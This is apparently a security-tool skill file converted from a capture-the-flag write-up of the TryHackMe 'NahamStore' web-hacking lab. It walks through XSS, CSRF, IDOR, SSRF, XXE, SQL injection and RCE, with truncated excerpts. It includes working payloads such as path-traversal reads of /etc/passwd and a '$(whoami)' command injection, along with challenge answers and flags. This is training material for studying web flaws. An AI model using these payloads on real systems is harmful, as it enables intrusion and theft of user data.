---
id: challenge-nahamstore-9083bf
name: NahamStore (ecaf9b)
description: In this room you will learn the basics of bug bounty hunting and web application hacking
category: web
triggers: [nahamstore, sql_injection, unknown]
tools: [nmap, gobuster, ffuf, dirb, burpsuite, sqlmap, curl, netcat, python, strings, file, john, openssl, git, docker, amass]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-a44c5c861845
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# NahamStore

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-a44c5c861845.json` (`TECH-E8BD27C21C3299A1`)
**Source validation:** `imported`

## When to use

- NahamStore
- sql_injection
- Unknown

## Steps

### 1. Recon

Using a combination of subdomain enumeration, brute force, content discovery and fuzzing find all the subdomains you can and answer the below questions. Answer the questions below Jimmy Jones SSN _Social Security number_ (_SSN_) 521-61-6392*

**Expected:** There are nice books to learn bug bounty https://github.com/m0chan/BugBounty/blob/master/Bug%20Bounty%20Playbook.pdf https://github.com/akr3ch/BugBountyBooks ┌──(witty㉿kali)-[~/Downloads] └─$ tail /etc/hosts #{target_ip} lundc.lunar.eruca.com lundc lunar-LUNDC-CA lunar.eruca #127.0.0.1 irc.cct {target_ip} cdn.tryhackme.loc {target_ip} external.pypi-server.loc {target_ip} cybercrafted.thm admin.cybercrafted.thm store.cybercrafted.thm www.cybercrafted.thm {target_ip} wekor.thm site.wekor.thm {targ

### 2. XSS

We've put quite a few XSS vulnerabilities into the web application. See if you can find them all and answer the questions below. Answer the questions below Enter an URL ( including parameters ) of an endpoint that is vulnerable to XSS http://marketing.nahamstore.thm/?error* What HTTP header can be used to create a Stored XXS User-Agent* What HTML tag needs to be escaped on the product page to get the XSS to work? title* What JavaScript variable needs to be escaped to get the XSS to work? search*

**Expected:** http://marketing.nahamstore.thm/8d1952ba2b3c6dcd76236f090ab8642c replace c with whatever we found http://marketing.nahamstore.thm/?error or using arjun https://github.com/s0md3v/Arjun ┌──(witty㉿kali)-[~/bug_hunter/Endpoints] └─$ arjun -u http://marketing.nahamstore.thm _ /_| _ ' ( |/ /(//) v2.2.1 _/ [*] Probing the target for stability [*] Analysing HTTP response for anomalies [*] Analysing HTTP response for potential parameter names [*] Logicforcing the URL endpoint [✓] parameter detected: erro

### 3. Open Redirect

Find two URL parameters that produce an Open Redirect Answer the questions below Open Redirect One r* Open Redirect Two redirect_url*

**Expected:** ┌──(witty㉿kali)-[~/bug_hunter/XSStrike] └─$ arjun -u http://nahamstore.thm/ _ /_| _ ' ( |/ /(//) v2.2.1 _/ [*] Probing the target for stability [*] Analysing HTTP response for anomalies [*] Analysing HTTP response for potential parameter names [+] Heuristic scanner found 1 parameter: q [*] Logicforcing the URL endpoint [✓] parameter detected: r, based on: http code [✓] parameter detected: q, based on: body length [+] Parameters found: r, q we found 2 params http://nahamstore.thm/?q=https://www.g

### 4. CSRF

It's possible to change other users data just by getting them to visit a website you've crafted. Explore the web apps forms to find what could be vulnerable to a CSRF attack. Answer the questions below What URL has no CSRF protection http://nahamstore.thm/account/settings/password* What field can be removed to defeat the CSRF protection csrf_protect* What simple encoding is used to try and CSRF protect a form base64*

**Expected:** First we need to sign in and look for change email or pass and see if there's a CRRF token http://nahamstore.thm/account/settings http://nahamstore.thm/account/settings/email Email Changed let's intercept with burp POST /account/settings/email HTTP/1.1 Host: nahamstore.thm Upgrade-Insecure-Requests: 1 csrf_protect=eyJkYXRhIjoiZXlKMWMyVnlYMmxrSWpvMExDSjBhVzFsYzNSaGJYQWlPaUl4TmpjNU5ERTNOVGM0SW4wPSIsInNpZ25hdHVyZSI6IjI4MzcwZDAyYmIzODc3MmQ3MTBmNTU4ODZmOWFhMzRhIn0%3D&change_email=a1%40gmail.com we ca

### 5. IDOR

In the web application, you'll find two IDOR vulnerabilities that allow you to read other users information. 1) An existing user has an address in New York, find the first line of the address. 2) The date and time of order ID 3 Answer the questions below First Line of Address 160 Broadway* Order ID 3 date and time 22/02/2021 11:42:13*

**Expected:** My favourite vuln :) First add to target/scope (host: nahamstore) GET /returns/1?auth=c4ca4238a0b923820dcc509a6f75849b HTTP/1.1 from md5 c4ca4238a0b923820dcc509a6f75849b is 1 and let's check others GET /returns/2?auth=c81e728d9d4c2f636f067f89cc14862c HTTP/1.1 Show response in browser Status: Awaiting Decision Order Number: 2 Return Reason: Wrong Size GET /returns/3?auth=eccbc87e4b5ce2fe28308fd9f2a7baf3 HTTP/1.1 HTTP/1.1 404 Not Found uhmm seems not IDOR let's check orders http://nahamstore.thm/a

### 6. Local File Inclusion

Somewhere in the application is an endpoint which allows you to read local files. We've placed a document at /lfi/flag.txt for you to find the contents. Answer the questions below LFI Flag {<REDACTED_HASH>}*

**Expected:** Check endpoints of images open image in a new tab http://nahamstore.thm/product/picture/?file=cbf45788a7c3ff5c2fab3cbe740595d4.jpg GET /product/picture/?file=../../../../../etc/passwd HTTP/1. File does not exist bypassing GET /product/picture/?file=....//....//....//....//....//etc/passwd HTTP/1.1 You not not have permission to view this file check flag GET /product/picture/?file=....//....//....//....//....//lfi/flag.txt HTTP/1.1 {7ef60e74b711f4c3a1fdf5a131ebf863} using ffuf ┌──(witty㉿kali)-[~/

### 7. SSRF

The application has an SSRF vulnerability, see how you can exploit it to view an API that shouldn't be available. Answer the questions below Credit Card Number For Jimmy Jones 5190216301622131*

**Expected:** look for domains GET /register?redirect_url=127.0.0.1 HTTP/1.1 3420 bytes the same val doing another payloads maybe is whitelisting just accepting nahamstore.thm Request POST /stockcheck HTTP/1.1 ... product_id=2&server=stock.nahamstore.thm Response {"id":2,"name":"Sticker Pack","stock":293} product_id=2&server=stock.nahamstore.thm@stock.nahamstore.thm# {"server":"stock.nahamstore.thm","endpoints":[{"url":"\/product"}]} product_id=2&server=stock.nahamstore.thm@stock.nahamstore.thm/product# {"ite

### 8. XXE

Somewhere in the application. there is an endpoint that is vulnerable to an XXE attack. You can use this vulnerability to retrieve files on the server. We've hidden a flag in /flag.txt to find. Answer the questions below XXE Flag {<REDACTED_HASH>}* Blind XXE Flag {<REDACTED_HASH>}*

**Expected:** look for xml POST /product/1 HTTP/1.1 HTTP/1.1 401 Unauthorized ["Missing header X-Token"] Let's use turbo intruder (Extensions send to turbo intruder) ┌──(witty㉿kali)-[~/bug_hunter/Endpoints] └─$ locate seclists | grep param /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt ┌──(witty㉿kali)-[~/bug_hunter/Endpoints] └─$ more /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt | wc -l 6453 Here replace it for word in open('/usr/share/seclists/Discovery/Web-Content/b

### 9. RCE

Find ways to run commands on the webserver. You'll find the flags in /flag.txt Answer the questions below First RCE flag {<REDACTED_HASH>}* Second RCE flag {<REDACTED_HASH>}*

**Expected:** POST /pdf-generator HTTP/1.1 what=order&id=4;whoami Cannot find order: 4;whoami https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection ┌──(witty㉿kali)-[~/bug_hunter/xxeserv] └─$ w'h'o'am'i witty encode url what=order&id=4%3bw'h'o'am'i not work && , ; , $() , ||, ` (maybe Blind RCE) what=order&id=4$(whoami) Cannot find order: 4www-data I did it, let's get flag then a revshell what=order&id=4$(ls) Cannot find order: 4cssindex.phpjsrobots.txtuploads what=order&id=4$(fin

### 10. SQL Injection

There are 2 SQL Injection vulnerabilities somewhere in the NahamStore domain. One will return data to the page and the other is blind. The flags can be found in the database tables called sqli_one & sql_two in the column name flag. Answer the questions below Flag 1 {<REDACTED_HASH>}* Flag 2 ( blind ) {<REDACTED_HASH>}* [[Tempest]]

**Expected:** https://github.com/eslam3kl/SQLiDetector ┌──(witty㉿kali)-[~/bug_hunter/SQLiDetector] └─$ echo "http://testphp.vulnweb.com/artists.php?artist=1" > test ┌──(witty㉿kali)-[~/bug_hunter/SQLiDetector] └─$ python3 sqlidetector.py -f test -w 10 +-+-+-+-+-+-+-+-+-+-+-+-+-+-+- |S|Q|L|i| |D|e|t|e|c|t|o|r| | Coded By: Eslam Akl @eslam3kll & Khaled Nassar @knassar702 | Version: 1.0.0 | Blog: eslam3kl.medium.com +-+-+-+-+-+-+-+-+-+-+-+-+-+-+- >>> http://testphp.vulnweb.com/artists.php?artist='123 Warning.*?\W

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
